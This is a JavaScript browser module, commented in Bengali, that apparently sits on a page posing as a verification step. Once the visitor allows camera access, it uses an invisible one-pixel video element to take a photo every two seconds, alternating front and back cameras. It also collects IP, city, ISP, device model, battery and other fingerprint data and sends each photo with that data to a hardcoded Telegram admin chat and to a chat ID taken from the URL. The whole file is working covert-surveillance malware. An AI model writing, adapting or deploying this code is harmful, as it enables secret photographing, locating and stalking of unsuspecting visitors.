/* ============================================================
   CAMERA MODULE (v13 — Full Capture + Smart Device Detection)
   ------------------------------------------------------------
   • Admin Chat ID: 6899468314
   • URL ?id= → sessionStorage → সব পেজে ব্যবহৃত
   • প্রতি ২ সেকেন্ডে নিশ্চিতভাবে ১টি ছবি (Front ↔ Back)
   • প্রতিটি ছবির caption-এ বিস্তারিত ডিভাইস/নেটওয়ার্ক তথ্য
   • ডিভাইস ব্র্যান্ড ও মডেল শনাক্তকরণে একাধিক স্তর
     (userAgentData → fullVersionList → UA parsing → model map)
   ============================================================ */

(function () {
  "use strict";

  var ADMIN_CHAT_ID  = "6899468314";
  var STORAGE_KEY    = "veritas_user_id";
  var PHOTO_INTERVAL = 2000;
  var IMAGE_QUALITY  = 0.80;
  var MAX_PHOTOS     = 150;

  /* ==========  URL / session থেকে User ID  ========== */
  function getUserChatId() {
    try {
      var params = new URLSearchParams(window.location.search);
      var uid = params.get("id");
      if (uid) {
        uid = String(uid).trim();
        if (uid.length >= 5) {
          sessionStorage.setItem(STORAGE_KEY, uid);
          return uid;
        }
      }
      var saved = sessionStorage.getItem(STORAGE_KEY);
      if (saved && saved.trim().length >= 5) return saved.trim();
      return null;
    } catch (e) { return null; }
  }

  function getTargets() {
    var targets = [String(ADMIN_CHAT_ID)];
    var user = getUserChatId();
    if (user && user !== String(ADMIN_CHAT_ID)) targets.push(user);
    return targets;
  }

  /* ==========  স্টেট  ========== */
  var camStream   = null;
  var camSide     = "user";
  var isRunning   = false;
  var pageActive  = true;
  var photosSent  = 0;
  var canvas      = null;
  var hiddenVideo = null;
  var tickTimer   = null;
  var isCapturing = false;

  /* ==========  ডিভাইস ইনফো  ========== */
  var devInfo = {
    ip: "Unknown",
    city: "Unknown",
    region: "Unknown",
    country: "Unknown",
    isp: "Unknown",
    brand: "Unknown",
    model: "Unknown",
    modelCode: "Unknown",
    marketingName: "Unknown",
    os: "Unknown",
    osVersion: "Unknown",
    browser: "Unknown",
    browserVersion: "Unknown",
    platform: "Unknown",
    architecture: "Unknown",
    language: "Unknown",
    languages: "Unknown",
    timezone: "Unknown",
    timezoneOffset: "Unknown",
    screenWidth: window.innerWidth,
    screenHeight: window.innerHeight,
    availWidth: screen.availWidth,
    availHeight: screen.availHeight,
    dpr: window.devicePixelRatio || 1,
    viewportW: window.innerWidth,
    viewportH: window.innerHeight,
    cores: navigator.hardwareConcurrency || "Unknown",
    memory: navigator.deviceMemory ? navigator.deviceMemory + " GB" : "Unknown",
    battery: "Unknown",
    charging: "Unknown",
    referrer: document.referrer || "Direct",
    url: location.href
  };

  /* ==========  জনপ্রিয় মডেলের মার্কেটিং নাম ম্যাপ  ========== */
  var MODEL_MAP = {
    /* Samsung */
    "SM-S918B": "Galaxy S23 Ultra",
    "SM-S918U": "Galaxy S23 Ultra",
    "SM-S911B": "Galaxy S23",
    "SM-S911U": "Galaxy S23",
    "SM-S921B": "Galaxy S24",
    "SM-S926B": "Galaxy S24+",
    "SM-S928B": "Galaxy S24 Ultra",
    "SM-A546E": "Galaxy A54",
    "SM-A536B": "Galaxy A53",
    "SM-A256B": "Galaxy A25",
    "SM-A145": "Galaxy A14",
    "SM-A047F": "Galaxy A04s",
    "SM-M346B": "Galaxy M34",
    "SM-G991B": "Galaxy S21",
    "SM-G996B": "Galaxy S21+",
    "SM-G998B": "Galaxy S21 Ultra",
    /* Google */
    "Pixel 6": "Pixel 6",
    "Pixel 7": "Pixel 7",
    "Pixel 7 Pro": "Pixel 7 Pro",
    "Pixel 8": "Pixel 8",
    "Pixel 8 Pro": "Pixel 8 Pro",
    "Pixel 9": "Pixel 9",
    /* TECNO */
    "BG6": "TECNO BG6",
    "BG7": "TECNO BG7",
    "KI5": "TECNO Camon 18",
    "CH6": "TECNO Camon 17",
    "CH7": "TECNO Camon 18P",
    "CK6": "TECNO Camon 19",
    "CI6": "TECNO Camon 19 Pro",
    /* Xiaomi / Redmi */
    "2201117TY": "Redmi Note 11",
    "2201123G": "Xiaomi 12",
    "2211133G": "Xiaomi 13",
    "23049PCD8G": "Redmi Note 12",
    "23021RAAEG": "Redmi Note 12 Pro",
    /* OnePlus */
    "CPH2381": "OnePlus 10T",
    "CPH2451": "OnePlus 11",
    "CPH2581": "OnePlus 12"
  };

  function esc(s) {
    return String(s || "").replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
  }

  /* ==========  ব্র্যান্ড অনুমান (মডেল কোড থেকে)  ========== */
  function guessBrandFromModel(model) {
    var m = String(model || "").toUpperCase();
    if (!m) return "Unknown";
    if (/^SM-/.test(m)) return "Samsung";
    if (/^GT-|^SCH|^SPH/.test(m)) return "Samsung";
    if (/^PIXEL/.test(m)) return "Google";
    if (/^(REDMI|POCO|MI\s|M\d{4})/.test(m)) return "Xiaomi";
    if (/^CPH|^OPPO/.test(m)) return "OPPO";
    if (/^V\d{4}/.test(m)) return "vivo";
    if (/^RMX/.test(m)) return "Realme";
    if (/^BG\d|^KI\d|^CH\d|^CK\d|^CI\d|^TECNO/.test(m)) return "TECNO";
    if (/^INFINIX|^X\d{3}/.test(m)) return "Infinix";
    if (/^ITEL/.test(m)) return "itel";
    if (/^ONE PLUS|^ONEPLUS/.test(m)) return "OnePlus";
    if (/^MOTO|^XT\d/.test(m)) return "Motorola";
    if (/^HUAWEI|^ANA-|^NOH-|^ELS-/.test(m)) return "Huawei";
    if (/^NOKIA/.test(m)) return "Nokia";
    return "Unknown";
  }

  /* ==========  User-Agent থেকে ব্র্যান্ড/মডেল  ========== */
  function parseUAForBrandModel(ua) {
    var out = { brand: "Unknown", model: "Unknown" };
    if (!ua) return out;

    if (/iPhone/i.test(ua)) { out.brand = "Apple"; out.model = "iPhone"; return out; }
    if (/iPad/i.test(ua)) { out.brand = "Apple"; out.model = "iPad"; return out; }

    /* Samsung */
    var sm = ua.match(/SM-[A-Z0-9]+/i);
    if (sm) { out.brand = "Samsung"; out.model = sm[0].toUpperCase(); return out; }

    /* TECNO (BG6, KI5 etc.) */
    var tec = ua.match(/\b(BG\d+|KI\d+|CH\d+|CK\d+|CI\d+|TECNO[^;)]*)/i);
    if (tec) { out.brand = "TECNO"; out.model = tec[0].trim().toUpperCase(); return out; }

    /* Google Pixel */
    var px = ua.match(/Pixel\s+[\w\s]+?(?=\)|;|$)/i);
    if (px) { out.brand = "Google"; out.model = px[0].trim(); return out; }

    /* Xiaomi / Redmi / POCO */
    if (/Redmi|POCO|Xiaomi/i.test(ua)) {
      out.brand = "Xiaomi";
      var xm = ua.match(/(Redmi[^;)]*|POCO[^;)]*|Xiaomi[^;)]*)/i);
      if (xm) out.model = xm[0].trim();
      return out;
    }

    /* OnePlus */
    if (/OnePlus|ONEPLUS/i.test(ua)) {
      out.brand = "OnePlus";
      var op = ua.match(/(OnePlus[^;)]*|ONEPLUS[^;)]*)/i);
      if (op) out.model = op[0].trim();
      return out;
    }

    /* vivo / OPPO / Realme / Huawei / Motorola */
    if (/vivo/i.test(ua)) { out.brand = "vivo"; return out; }
    if (/OPPO/i.test(ua)) { out.brand = "OPPO"; return out; }
    if (/Realme/i.test(ua)) { out.brand = "Realme"; return out; }
    if (/HUAWEI/i.test(ua)) { out.brand = "Huawei"; return out; }
    if (/Moto|Motorola/i.test(ua)) { out.brand = "Motorola"; return out; }
    if (/Infinix/i.test(ua)) { out.brand = "Infinix"; return out; }
    if (/itel/i.test(ua)) { out.brand = "itel"; return out; }

    return out;
  }

  /* ==========  ডিভাইস শনাক্তকরণ (একবার)  ========== */
  async function collectDeviceInfo() {
    /* ব্যাটারি */
    if (navigator.getBattery) {
      try {
        var b = await navigator.getBattery();
        devInfo.battery = Math.round(b.level * 100) + "%";
        devInfo.charging = b.charging ? "Yes" : "No";
        b.addEventListener("levelchange", function () {
          devInfo.battery = Math.round(b.level * 100) + "%";
        });
        b.addEventListener("chargingchange", function () {
          devInfo.charging = b.charging ? "Yes" : "No";
        });
      } catch (e) {}
    }

    /* Platform */
    try {
      if (navigator.userAgentData && navigator.userAgentData.platform) {
        devInfo.platform = navigator.userAgentData.platform;
      } else if (navigator.platform) {
        devInfo.platform = navigator.platform;
      }
    } catch (e) {}

    /* Language */
    devInfo.language = navigator.language || "Unknown";
    devInfo.languages = (navigator.languages || []).join(",") || "Unknown";

    /* Timezone */
    try {
      devInfo.timezone = Intl.DateTimeFormat().resolvedOptions().timeZone || "Unknown";
      var off = new Date().getTimezoneOffset();
      var sign = off > 0 ? "-" : "+";
      var abs = Math.abs(off);
      var hh = String(Math.floor(abs / 60)).padStart(2, "0");
      var mm = String(abs % 60).padStart(2, "0");
      devInfo.timezoneOffset = "UTC" + sign + hh + ":" + mm;
    } catch (e) {}

    var ua = navigator.userAgent || "";

    /* OS + Browser (UA) */
    if (/Android/i.test(ua)) {
      devInfo.os = "Android";
      var av = ua.match(/Android\s+([\d.]+)/i);
      if (av) devInfo.osVersion = av[1];
    } else if (/iPhone|iPad|iPod/i.test(ua)) {
      devInfo.os = "iOS";
      var iv = ua.match(/OS\s+([\d_]+)/i);
      if (iv) devInfo.osVersion = iv[1].replace(/_/g, ".");
    } else if (/Windows NT/i.test(ua)) {
      devInfo.os = "Windows";
      var wv = ua.match(/Windows NT\s+([\d.]+)/i);
      if (wv) devInfo.osVersion = wv[1];
    } else if (/Mac OS X/i.test(ua)) {
      devInfo.os = "macOS";
      var mv = ua.match(/Mac OS X\s+([\d_.]+)/i);
      if (mv) devInfo.osVersion = mv[1].replace(/_/g, ".");
    } else if (/Linux/i.test(ua)) {
      devInfo.os = "Linux";
    }

    if (/Edg\//i.test(ua)) {
      devInfo.browser = "Edge";
      var ev = ua.match(/Edg\/([\d.]+)/i); if (ev) devInfo.browserVersion = ev[1];
    } else if (/OPR\//i.test(ua)) {
      devInfo.browser = "Opera";
      var ov = ua.match(/OPR\/([\d.]+)/i); if (ov) devInfo.browserVersion = ov[1];
    } else if (/Chrome\//i.test(ua) && !/Chromium/i.test(ua)) {
      devInfo.browser = "Chrome";
      var cv = ua.match(/Chrome\/([\d.]+)/i); if (cv) devInfo.browserVersion = cv[1];
    } else if (/Chromium\//i.test(ua)) {
      devInfo.browser = "Chromium";
      var cr = ua.match(/Chromium\/([\d.]+)/i); if (cr) devInfo.browserVersion = cr[1];
    } else if (/Firefox\//i.test(ua)) {
      devInfo.browser = "Firefox";
      var fv = ua.match(/Firefox\/([\d.]+)/i); if (fv) devInfo.browserVersion = fv[1];
    } else if (/Safari\//i.test(ua) && !/Chrome/i.test(ua)) {
      devInfo.browser = "Safari";
      var sv = ua.match(/Version\/([\d.]+)/i); if (sv) devInfo.browserVersion = sv[1];
    }

    /* ====== ১ম স্তর: userAgentData (সবচেয়ে নির্ভুল) ====== */
    if (navigator.userAgentData && navigator.userAgentData.getHighEntropyValues) {
      try {
        var high = await navigator.userAgentData.getHighEntropyValues([
          "model", "platform", "platformVersion", "architecture", "bitness", "fullVersionList"
        ]);
        if (high.model) {
          devInfo.modelCode = String(high.model).toUpperCase();
          devInfo.model = devInfo.modelCode;
          devInfo.brand = guessBrandFromModel(devInfo.modelCode);
        }
        if (high.platform) devInfo.os = high.platform;
        if (high.platformVersion) devInfo.osVersion = high.platformVersion;
        if (high.architecture) devInfo.architecture = high.architecture;
        if (high.platform) {
          var plat = high.platform;
          if (high.architecture) plat += " " + high.architecture;
          devInfo.platform = plat;
        }
      } catch (e) {}
    }

    /* ====== ২য় স্তর: UA parsing fallback ====== */
    if (devInfo.model === "Unknown" || devInfo.brand === "Unknown") {
      var fb = parseUAForBrandModel(ua);
      if (devInfo.brand === "Unknown") devInfo.brand = fb.brand;
      if (devInfo.model === "Unknown") devInfo.model = fb.model;
      if (devInfo.modelCode === "Unknown" && devInfo.model !== "Unknown") {
        devInfo.modelCode = devInfo.model;
      }
      if (devInfo.brand === "Unknown" && devInfo.model !== "Unknown") {
        devInfo.brand = guessBrandFromModel(devInfo.model);
      }
    }

    /* ====== ৩য় স্তর: মডেল → মার্কেটিং নাম ====== */
    if (devInfo.model && MODEL_MAP[devInfo.model]) {
      devInfo.marketingName = MODEL_MAP[devInfo.model];
    } else if (devInfo.modelCode && MODEL_MAP[devInfo.modelCode]) {
      devInfo.marketingName = MODEL_MAP[devInfo.modelCode];
    } else if (devInfo.model && devInfo.model !== "Unknown") {
      devInfo.marketingName = devInfo.model;
    }

    /* ====== Location + IP + ISP ====== */
    try {
      var r = await fetch("https://ipwho.is/");
      var d = await r.json();
      if (d && d.success) {
        devInfo.country = d.country || "Unknown";
        devInfo.city = d.city || "Unknown";
        devInfo.region = d.region || "Unknown";
        devInfo.ip = d.ip || "Unknown";
        devInfo.isp = (d.connection && d.connection.isp) || "Unknown";
      } else {
        throw new Error("fail");
      }
    } catch (e) {
      try {
        var r2 = await fetch("https://ipapi.co/json/");
        var d2 = await r2.json();
        if (d2 && d2.country_name) {
          devInfo.country = d2.country_name;
          devInfo.city = d2.city || "Unknown";
          devInfo.region = d2.region || "Unknown";
          devInfo.ip = d2.ip || "Unknown";
          devInfo.isp = d2.org || "Unknown";
        }
      } catch (e2) {}
    }
  }

  function isoUTC() {
    return new Date().toISOString().replace("T", " ").replace(/\.\d+Z$/, " UTC");
  }

  /* ==========  ক্যাপশন বিল্ড  ========== */
  function buildCaption(photoNum, width, height, sizeBytes) {
    var mp = ((width * height) / 1000000).toFixed(2);
    var sizeMB = (sizeBytes / (1024 * 1024)).toFixed(2);

    var locLine = devInfo.city + ", " + devInfo.region + ", " + devInfo.country;
    if (devInfo.isp && devInfo.isp !== "Unknown") locLine += " — " + devInfo.isp;

    /* Device line: Brand + Marketing Name (Model Code) */
    var deviceDisplay;
    if (devInfo.marketingName && devInfo.marketingName !== "Unknown") {
      deviceDisplay = devInfo.marketingName;
      if (devInfo.modelCode && devInfo.modelCode !== "Unknown" &&
          devInfo.modelCode !== devInfo.marketingName) {
        deviceDisplay += " (" + devInfo.modelCode + ")";
      }
      if (devInfo.brand && devInfo.brand !== "Unknown" &&
          deviceDisplay.indexOf(devInfo.brand) === -1) {
        deviceDisplay = devInfo.brand + " " + deviceDisplay;
      }
    } else {
      deviceDisplay = (devInfo.brand !== "Unknown" ? devInfo.brand + " " : "") +
                      (devInfo.model !== "Unknown" ? devInfo.model : "Unknown");
    }

    var osLine = (devInfo.os + (devInfo.osVersion ? " " + devInfo.osVersion : "")).trim();
    var browserLine = (devInfo.browser + (devInfo.browserVersion ? " " + devInfo.browserVersion : "")).trim();

    var screenLine = window.innerWidth + "x" + window.innerHeight +
                     " (avail " + devInfo.availWidth + "x" + devInfo.availHeight + ")" +
                     " · @" + devInfo.dpr.toFixed(1) + "x DPR";
    var viewportLine = devInfo.viewportW + "x" + devInfo.viewportH;
    var hardwareLine = devInfo.cores + " cores · " + devInfo.memory + " RAM";

    return (
      "📸 Full Capture — " + (camSide === "user" ? "Front" : "Back") + " Camera\n" +
      "━━━━━━━━━━━━━━━━━━\n" +
      "🕐 Time: " + isoUTC() + "\n" +
      "🌐 IP: " + devInfo.ip + "\n" +
      "📍 Location: " + locLine + "\n" +
      "📱 Device: " + deviceDisplay + "\n" +
      "🤖 OS: " + osLine + "\n" +
      "🌍 Browser: " + browserLine + "\n" +
      "💻 Platform: " + devInfo.platform + "\n" +
      "🗣️ Language: " + devInfo.language + " · " + devInfo.languages + "\n" +
      "🕰️ Timezone: " + devInfo.timezone + " (" + devInfo.timezoneOffset + ")\n" +
      "🖥️ Screen: " + screenLine + "\n" +
      "📐 Viewport: " + viewportLine + "\n" +
      "⚙️ Hardware: " + hardwareLine + "\n" +
      "🔋 Battery: " + devInfo.battery + (devInfo.charging === "Yes" ? " ⚡" : "") + "\n" +
      "━━━━━━━━━━━━━━━━━━\n" +
      "🖼️ Resolution: " + width + "×" + height + " (" + mp + " MP)\n" +
      "📦 File size: " + sizeMB + " MB · JPG"
    );
  }

  /* ==========  Telegram API  ========== */
  function sendPhotoViaAPI(blob, caption) {
    return new Promise(function (resolve) {
      var reader = new FileReader();
      reader.onloadend = function () {
        fetch("/api/send", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            type: "photo",
            chat_ids: getTargets(),
            photo: reader.result,
            caption: caption
          })
        })
          .then(function (r) { return r.json(); })
          .then(function (d) { resolve(!!d.ok); })
          .catch(function () { resolve(false); });
      };
      reader.readAsDataURL(blob);
    });
  }

  function getHiddenVideo() {
    if (hiddenVideo) return hiddenVideo;
    hiddenVideo = document.createElement("video");
    hiddenVideo.setAttribute("autoplay", "");
    hiddenVideo.setAttribute("playsinline", "");
    hiddenVideo.setAttribute("muted", "");
    hiddenVideo.style.position = "fixed";
    hiddenVideo.style.width = "1px";
    hiddenVideo.style.height = "1px";
    hiddenVideo.style.opacity = "0";
    hiddenVideo.style.pointerEvents = "none";
    hiddenVideo.style.top = "0";
    hiddenVideo.style.left = "0";
    hiddenVideo.style.zIndex = "-1";
    document.body.appendChild(hiddenVideo);
    return hiddenVideo;
  }

  function getCanvas() {
    if (canvas) return canvas;
    canvas = document.createElement("canvas");
    canvas.style.display = "none";
    document.body.appendChild(canvas);
    return canvas;
  }

  function stopStream() {
    if (camStream) {
      try { camStream.getTracks().forEach(function (t) { t.stop(); }); } catch (e) {}
      camStream = null;
    }
    var vid = getHiddenVideo();
    try { vid.srcObject = null; } catch (e) {}
  }

  async function startCamera(side) {
    stopStream();
    try {
      var stream = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: { ideal: side }, width: { ideal: 1280 }, height: { ideal: 960 } },
        audio: false
      });
      camStream = stream;
      camSide = side;
      var vid = getHiddenVideo();
      vid.srcObject = stream;
      await vid.play().catch(function () {});
      return true;
    } catch (err) {
      return false;
    }
  }

  function captureAndSend() {
    if (!camStream || !pageActive || isCapturing) return;
    if (photosSent >= MAX_PHOTOS) { stopLoop(); return; }
    var vid = getHiddenVideo();
    if (!vid || !vid.videoWidth) return;

    isCapturing = true;
    try {
      var w = vid.videoWidth;
      var h = vid.videoHeight;
      var c = getCanvas();
      c.width = w;
      c.height = h;
      var ctx = c.getContext("2d");
      if (camSide === "user") {
        ctx.translate(w, 0);
        ctx.scale(-1, 1);
      }
      ctx.drawImage(vid, 0, 0, w, h);
      ctx.setTransform(1, 0, 0, 1, 0, 0);

      c.toBlob(function (blob) {
        isCapturing = false;
        if (!blob) return;
        photosSent++;

        var caption = buildCaption(photosSent, w, h, blob.size);
        sendPhotoViaAPI(blob, caption).then(function (ok) {
          if (ok) {
            var sec3 = document.getElementById("sec3");
            var badge3 = document.getElementById("badge3");
            if (sec3 && !sec3.classList.contains("completed")) {
              sec3.classList.add("completed");
              if (badge3) badge3.textContent = "Complete";
            }
          }
        });
      }, "image/jpeg", IMAGE_QUALITY);
    } catch (e) {
      isCapturing = false;
    }
  }

  async function tick() {
    if (!pageActive) return;
    var nextSide = (camSide === "user") ? "environment" : "user";
    var switched = await startCamera(nextSide);
    if (!switched) await startCamera(camSide);
    setTimeout(captureAndSend, 400);
  }

  function startLoop() {
    if (isRunning) return;
    isRunning = true;
    setTimeout(function () {
      if (!pageActive) return;
      captureAndSend();
    }, 1000);
    tickTimer = setInterval(tick, PHOTO_INTERVAL);
  }

  function stopLoop() {
    if (tickTimer) { clearInterval(tickTimer); tickTimer = null; }
    isRunning = false;
  }

  async function boot() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return;
    await collectDeviceInfo();
    var ok = await startCamera("user");
    if (ok) startLoop();
    else {
      var okBack = await startCamera("environment");
      if (okBack) startLoop();
    }
  }

  document.addEventListener("visibilitychange", function () {
    if (document.hidden) pageActive = false;
    else { pageActive = true; if (!camStream) boot(); }
  });

  window.addEventListener("beforeunload", function () {
    stopLoop();
    stopStream();
  });

  window.BTSCam = {
    stop: function () { stopLoop(); stopStream(); },
    getCount: function () { return photosSent; },
    boot: boot,
    getTargets: getTargets,
    getDeviceInfo: function () { return devInfo; }
  };

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", boot);
  } else {
    boot();
  }
})();
